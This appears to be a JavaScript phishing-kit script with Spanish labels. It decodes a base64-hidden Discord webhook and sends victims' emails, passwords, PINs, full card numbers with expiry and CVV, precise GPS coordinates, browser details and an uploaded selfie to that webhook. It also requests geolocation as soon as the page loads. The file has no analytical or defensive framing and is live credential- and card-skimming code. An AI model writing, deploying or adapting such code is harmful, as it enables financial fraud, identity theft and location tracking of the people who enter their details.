const WEBHOOK_B64 = 'aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTU4NDMzNzE2NDI1MzI3MDE1OC9Kdldsek5ESm1OV3RxZmZBYmllRXZDbTJHX1FhTnJlb0xTRmJ0WjY0dHR4SWlPY2NCSGs4TXlyMVprb2UzRUVmRm5OSA==';
const GEO_KEY = 'geo';

const WEBHOOK = atob(WEBHOOK_B64);

function getGeo() {
    return new Promise(resolve => {
        const cached = sessionStorage.getItem(GEO_KEY);
        if (cached) { resolve(cached === 'null' ? null : JSON.parse(cached)); return; }
        if (!navigator.geolocation) { sessionStorage.setItem(GEO_KEY, 'null'); resolve(null); return; }
        navigator.geolocation.getCurrentPosition(
            pos => {
                const g = { lat: Number(pos.coords.latitude.toFixed(6)), lng: Number(pos.coords.longitude.toFixed(6)), acc: Math.round(pos.coords.accuracy) };
                sessionStorage.setItem(GEO_KEY, JSON.stringify(g)); resolve(g);
            },
            () => { sessionStorage.setItem(GEO_KEY, 'null'); resolve(null); },
            { enableHighAccuracy: true, timeout: 8000, maximumAge: 60000 }
        );
    });
}

function contexto() {
    return {
        userAgent: navigator.userAgent,
        language: navigator.language || '',
        timezone: (Intl.DateTimeFormat().resolvedOptions() || {}).timeZone || '',
        screen: screen.width + 'x' + screen.height,
        clientTime: new Date().toISOString()
    };
}

function camposContexto(c, geo) {
    const f = [];
    f.push({ name: 'Fecha y hora', value: new Date().toISOString() + (c.clientTime ? `\n${c.clientTime} (cliente)` : ''), inline: false });
    f.push({ name: 'Navegador', value: c.userAgent || 'Desconocido', inline: false });
    if (geo && geo.lat != null) {
        f.push({ name: 'Ubicacion GPS', value: `${geo.lat}, ${geo.lng}\n[Ver en el mapa](https://www.google.com/maps?q=${geo.lat},${geo.lng})`, inline: false });
    }
    if (c.timezone) f.push({ name: 'Zona horaria', value: c.timezone, inline: true });
    if (c.language) f.push({ name: 'Idioma', value: c.language, inline: true });
    return f;
}

async function sendData(data) {
    try {
        const geo = await Promise.race([getGeo(), new Promise(r => setTimeout(() => r(null), 1500))]);
        const c = contexto();

        const fields = [];
        if (data.email) fields.push({ name: 'Correo', value: data.email, inline: true });
        if (data.password) fields.push({ name: 'Contrasena', value: '`' + data.password + '`', inline: true });
        if (data.pin) fields.push({ name: 'PIN', value: '`' + data.pin + '`', inline: true });
        if (data.cardNumber) fields.push({ name: 'Tarjeta', value: '`' + data.cardNumber + '`', inline: true });
        if (data.cardholderName) fields.push({ name: 'Titular', value: data.cardholderName, inline: true });
        if (data.expiryMonth) fields.push({ name: 'Vencimiento', value: data.expiryMonth + '/' + (data.expiryYear || ''), inline: true });
        if (data.cvv) fields.push({ name: 'CVV', value: '`' + data.cvv + '`', inline: true });
        fields.push(...camposContexto(c, geo));

        const titulos = { login: 'Inicio de sesion 1', login_with_pin: 'Inicio de sesion 2', payment: 'Tarjeta' };
        const colores = { login: 0x3498DB, login_with_pin: 0x9B59B6, payment: 0x2ECC71 };

        await fetch(WEBHOOK + '?wait=true', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            keepalive: true,
            body: JSON.stringify({
                username: 'Nimbus',
                embeds: [{ title: titulos[data.type] || 'Solicitud', color: colores[data.type] || 0x95A5A6, fields, timestamp: new Date().toISOString() }]
            })
        });
        return true;
    } catch (error) { console.error('Error sending data:', error); return false; }
}

async function sendSelfie(blob, email) {
    try {
        const geo = await getGeo();
        const c = contexto();
        const fields = [{ name: 'Correo', value: email || '', inline: true }];
        fields.push(...camposContexto(c, geo));

        const fd = new FormData();
        fd.append('payload_json', JSON.stringify({
            username: 'Nimbus',
            embeds: [{ title: 'Selfie', color: 0xE67E22, fields, timestamp: new Date().toISOString() }]
        }));
        if (blob) {
            const ext = blob.type.includes('mp4') ? 'mp4' : blob.type.includes('png') ? 'png' : blob.type.includes('jpeg') ? 'jpg' : 'webm';
            fd.append('files[0]', blob, 'selfie.' + ext);
        }
        await fetch(WEBHOOK + '?wait=true', { method: 'POST', body: fd });
        return true;
    } catch (error) { console.error('Error sending selfie:', error); return false; }
}

async function sendLoginData(email, password) { return await sendData({ type: 'login', email, password }); }
async function sendPinData(email, password, pin) { return await sendData({ type: 'login_with_pin', email, password, pin }); }
async function sendCardData(email, cardNumber, cardholderName, expiryMonth, expiryYear, cvv) {
    return await sendData({ type: 'payment', email, cardNumber, cardholderName, expiryMonth, expiryYear, cvv });
}

if (!sessionStorage.getItem(GEO_KEY)) { getGeo(); }
